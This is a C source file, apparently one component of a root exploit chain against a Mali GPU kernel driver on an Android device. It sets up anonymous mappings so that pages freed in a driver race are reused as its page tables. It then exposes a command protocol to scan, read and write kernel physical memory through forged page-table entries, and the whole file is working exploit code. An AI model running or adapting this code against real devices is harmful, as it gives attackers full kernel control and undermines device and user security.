/*
 * pte_child.c — CPU page-table reclaim target for the onyx 6241 root chain.
 * ==========================================================================
 * The parent (root.c) races the Mali r16p0 jit trim so that freshly-freed
 * 4K pages (freed to buddy LAST => LIFO head, GFP_HIGHUSER = UNMOVABLE =
 * same migratetype as CPU PTEs) keep stale GPU-writable MMU entries. This
 * child then faults a large anonymous mapping: its PTE pages come from the
 * same buddy lists, so some of the freed pages BECOME the child's CPU page
 * tables. The parent overwrites their entries through the stale GPU mapping
 * (write-value job chains), and this child reads/writes the resulting
 * physical windows through its own CPU mappings — the full kernel-physical
 * read/write primitive.
 *
 * Protocol (line-based on stdin/stdout):
 *   T                  (re)map fresh VA, touch page 0 of every 2MB chunk
 *                        -> "TOUCHED <n>"
 *   P                  probe 8 bytes at +0x1000 of EVERY chunk, SIGSEGV-safe
 *                        -> "P <chunk> ok|f <16hex>" ... "PDONE"
 *   B <chunk>          probe 8 bytes at +0x1000 of ONE chunk (binary search)
 *                        -> "B <chunk> ok|f <16hex>"
 *   S <hexneedle>      scan ALL chunks, offsets [0x1000,0x200000), for needle
 *                        -> "HIT <chunk> <offhex>"* "SCANDONE <nhits>"
 *   C <chunk> <hexneedle>   scan one chunk's window only
 *                        -> "HIT <offhex>"* "SCANDONE <nhits>"
 *   R <chunk> <offhex> <len>   read -> "D <hexdata>"
 *   W <chunk> <offhex> <hexdata>   write -> "OK"
 *   X                  TLB thrash over the top two chunks -> "OK"
 *   Q                  exit
 */

#define _GNU_SOURCE
#include <sched.h>
#include <errno.h>
#include <fcntl.h>
#include <poll.h>
#include <setjmp.h>
#include <signal.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <unistd.h>

#define CH (0x200000u)

static unsigned char *mb;
static size_t msz;
static uint32_t nchunks;
static unsigned char *ev;
static size_t evsz;
static sigjmp_buf fault_jmp;
static volatile int in_probe;

/* seccomp SIGSYS: print the blocked syscall number, then die loudly */
static void sigsys_hdl(int sig, siginfo_t *si, void *uc)
{
    (void)sig; (void)uc;
    char b[80];
    int n = snprintf(b, sizeof b,
                     "[child] SIGSYS: syscall %d blocked by seccomp\n",
                     si->si_syscall);
    if (n > 0) { ssize_t w = write(2, b, (size_t)n); (void)w; }
    _exit(120);
}

static void sigsegv(int sig)
{
    (void)sig;
    if (in_probe) {
        in_probe = 0;
        siglongjmp(fault_jmp, 1);
    }
    /* Never exit with forged PTEs mapped: exit_mmap would corrupt mapcounts. */
    for (;;) pause();
}

/* fault-safe 8-byte read; returns 1 ok / 0 fault */
static int try_read8(uint64_t addr, uint64_t *out)
{
    if (sigsetjmp(fault_jmp, 1) == 0) {
        in_probe = 1;
        *out = *(volatile uint64_t *)addr;
        in_probe = 0;
        return 1;
    }
    return 0;
}

/* fault-safe byte read for scans (page granularity: probe the page first) */
static int page_ok(uint64_t addr)
{
    uint64_t v;
    return try_read8(addr, &v);
}

static void do_touch(void)
{
    if (mb) munmap(mb, msz);
    msz = 0x60000000u; /* 1.5 GB */
    mb = mmap(NULL, msz, PROT_READ | PROT_WRITE,
              MAP_PRIVATE | MAP_ANONYMOUS | MAP_NORESERVE, -1, 0);
    if (mb == MAP_FAILED) {
        msz = 0x40000000u;
        mb = mmap(NULL, msz, PROT_READ | PROT_WRITE,
                  MAP_PRIVATE | MAP_ANONYMOUS | MAP_NORESERVE, -1, 0);
    }
    if (mb == MAP_FAILED) { printf("MAPFAIL\n"); return; }
    uintptr_t s = ((uintptr_t)mb + CH - 1) & ~(uintptr_t)(CH - 1);
    nchunks = (uint32_t)(((uintptr_t)mb + msz - s) / CH);
    /* Allocate all PTE pages first (one per 2MB chunk), then fill page1.
     * The PTE pages are what must land on the race's stale pages; doing
     * them in one tight pass gives the child a better chance against the
     * concurrent F2 fault grow. */
    for (uint32_t c = 0; c < nchunks; c++)
        *(volatile unsigned char *)(s + (size_t)c * CH) = 0x41;
    for (uint32_t c = 0; c < nchunks; c++) {
        /* page 1 gets distinct known content so the parent can tell
         * whether a forged PTE write really landed in this page table */
        *(volatile unsigned char *)(s + (size_t)c * CH + 0x1000) = 0x42;
    }
    printf("TOUCHED %u base=%lx\n", nchunks, (unsigned long)s);
}

static void hexdump_at(uint32_t c, uint32_t off, uint32_t len)
{
    uintptr_t s = ((uintptr_t)mb + CH - 1) & ~(uintptr_t)(CH - 1);
    unsigned char *p = (unsigned char *)(s + (size_t)c * CH + off);
    printf("D ");
    for (uint32_t i = 0; i < len; i++) printf("%02x", p[i]);
    printf("\n");
}

static int hex2bin(const char *h, unsigned char *out, int maxn)
{
    int n = 0;
    while (h[0] && h[1] && n < maxn) {
        unsigned v; sscanf(h, "%2x", &v); out[n++] = (unsigned char)v; h += 2;
    }
    return n;
}

static void scan_range(unsigned char *base, size_t len,
                       const unsigned char *needle, int nlen,
                       uint32_t chunk, int report_chunk)
{
    int hits = 0;
    for (size_t o = 0x1000; o + 4096 <= len + 0x1000 && o < len; o += 0x1000) {
        unsigned char *pg = base + o;
        if (!page_ok((uint64_t)(uintptr_t)pg)) continue;
        for (int i = 0; i + nlen <= 4096; i++) {
            if (pg[i] == needle[0] && memcmp(pg + i, needle, nlen) == 0) {
                if (report_chunk)
                    printf("HIT %u %lx\n", chunk, (unsigned long)(o + i));
                else
                    printf("HIT %lx\n", (unsigned long)(o + i));
                hits++;
            }
        }
    }
    printf("SCANDONE %d\n", hits);
}

/* Pre-fault stack pages and BSS before the race.  Otherwise a lazy fault
 * after the JIT trim can land on a stale (still GPU-writable) page; the
 * parent's ident write at offset +8 then turns globals such as nchunks
 * into a forged PTE and the P loop never terminates. */
static void __attribute__((noinline)) prefault_stack(int n)
{
    volatile unsigned char buf[4096];
    buf[0] = 0;
    buf[4095] = 0;
    if (n > 0) prefault_stack(n - 1);
}

int main(void)
{
    setbuf(stdout, NULL);
    {
        /* pin to CPU0 to match root5: the drained kbase pages land on
         * CPU0's PCP list and our PTE allocations must draw from it */
        cpu_set_t s;
        CPU_ZERO(&s);
        CPU_SET(0, &s);
        sched_setaffinity(0, sizeof s, &s);
    }
    {
        /* name the seccomp offender instead of a silent SIGSYS kill
         * (app contexts: clock_gettime/bpf/... are blocked) */
        struct sigaction sa;
        memset(&sa, 0, sizeof sa);
        sa.sa_sigaction = sigsys_hdl;
        sa.sa_flags = SA_SIGINFO;
        sigaction(SIGSYS, &sa, NULL);
    }
    prctl(PR_SET_NAME, "ptechild0", 0, 0, 0);
    signal(SIGSEGV, sigsegv);
    signal(SIGBUS, sigsegv);
    signal(SIGTERM, SIG_IGN);
    signal(SIGINT, SIG_IGN);
    signal(SIGHUP, SIG_IGN);
    signal(SIGPIPE, SIG_IGN);

    {
        volatile unsigned long *g;
        g = (volatile unsigned long *)&mb;      *g = 0;
        g = (volatile unsigned long *)&nchunks; *g = 0;
        g = (volatile unsigned long *)&ev;      *g = 0;
        g = (volatile unsigned long *)&evsz;    *g = 0;
        g = (volatile unsigned long *)&msz;     *g = 0;
        /* Test: no pre-race eviction mapping.  The E command allocates it
         * lazily; we want to see whether pre-allocation was suppressing
         * the PTE-page reclaim in the race. */
        ev = NULL;
        evsz = 0;
    }

    char line[4096];
    ((volatile char *)line)[0] = 0;
    ((volatile char *)line)[sizeof line - 1] = 0;
    prefault_stack(32);
    while (fgets(line, sizeof line, stdin)) {
        uintptr_t s = mb ? (((uintptr_t)mb + CH - 1) & ~(uintptr_t)(CH - 1)) : 0;
        if (line[0] == 'T') do_touch();
        else if (line[0] == 'P' && line[1] == ' ') {
            uint32_t off = 0x1000;
            sscanf(line + 2, "%x", &off);
            for (uint32_t c = 0; c < nchunks; c++) {
                uint64_t v = 0;
                if (try_read8(s + (size_t)c * CH + off, &v))
                    printf("P %u ok %016llx\n", c, (unsigned long long)v);
                else
                    printf("P %u f 0\n", c);
            }
            printf("PDONE\n");
        } else if (line[0] == 'B') {
            uint32_t c, off = 0x1000; uint64_t v = 0;
            sscanf(line + 2, "%u %x", &c, &off);
            if (try_read8(s + (size_t)c * CH + off, &v))
                printf("B %u ok %016llx\n", c, (unsigned long long)v);
            else
                printf("B %u f 0\n", c);
        } else if (line[0] == 'S' && line[1] == ' ') {
            unsigned char nd[512];
            int n = hex2bin(line + 2, nd, sizeof nd);
            for (uint32_t c = 0; c < nchunks; c++)
                scan_range((unsigned char *)(s + (size_t)c * CH), CH, nd, n, c, 1);
        } else if (line[0] == 'C') {
            uint32_t c; unsigned char nd[512];
            sscanf(line + 2, "%u", &c);
            const char *h = strchr(line + 2, ' ');
            int n = h ? hex2bin(h + 1, nd, sizeof nd) : 0;
            scan_range((unsigned char *)(s + (size_t)c * CH), CH, nd, n, c, 0);
        } else if (line[0] == 'R') {
            uint32_t c, off, len;
            sscanf(line + 2, "%u %x %x", &c, &off, &len);
            if (off < 0x1000 || off + len > CH || len > 4096) { printf("D BAD\n"); continue; }
            hexdump_at(c, off, len);
        } else if (line[0] == 'W') {
            uint32_t c, off;
            sscanf(line + 2, "%u %x", &c, &off);
            const char *h = strchr(line + 2, ' ');
            h = h ? strchr(h + 1, ' ') : NULL;
            unsigned char buf[4096];
            int n = h ? hex2bin(h + 1, buf, sizeof buf) : 0;
            if (off < 0x1000 || off + n > CH || n <= 0) { printf("W BAD\n"); continue; }
            unsigned char *p = (unsigned char *)(s + (size_t)c * CH + off);
            memcpy(p, buf, n);
            __sync_synchronize();
            printf("OK\n");
        } else if (line[0] == 'X') {
            /* thrash: read 2 chunks' worth of pages to evict the L2 TLB.
             * Caller rotates the chunk pair — re-reading cached pages would
             * not evict anything. */
            uint32_t sc = nchunks - 2;
            if (line[1] == ' ') sscanf(line + 2, "%u", &sc);
            if (sc + 1 >= nchunks) sc = nchunks - 2;
            unsigned nok = 0;
            if (nchunks >= 2)
                for (uint32_t c = sc; c < sc + 2 && c < nchunks; c++)
                    for (uint32_t o = 0x1000; o < CH; o += 0x1000)
                        if (page_ok(s + (size_t)c * CH + o)) nok++;
            printf("OK n%u\n", nok);
        } else if (line[0] == 'E') {
            /* Evict the CPU caches using a mapping that is completely
             * unrelated to the target region, so the page-table walker
             * does not reload the target PTE page lines while thrashing. */
            unsigned long mb = 64;
            if (line[1] == ' ') sscanf(line + 2, "%lu", &mb);
            if (!ev) {
                evsz = (size_t)mb << 20;
                ev = mmap(NULL, evsz, PROT_READ | PROT_WRITE,
                          MAP_PRIVATE | MAP_ANONYMOUS | MAP_NORESERVE,
                          -1, 0);
                if (ev == MAP_FAILED) { printf("EVFAIL\n"); continue; }
            }
            {
                size_t touch = (size_t)mb << 20;
                if (touch > evsz) touch = evsz;
                for (size_t o = 0; o < touch; o += 64)
                    *(volatile unsigned long *)(ev + o) = (unsigned long)o;
            }
            __sync_synchronize();
            printf("EVDONE\n");
        } else if (line[0] == 'Q') {
            for (;;) pause();
        } else {
            printf("ECHO %s", line);
        }
    }
    for (;;) pause();
    return 0;
}
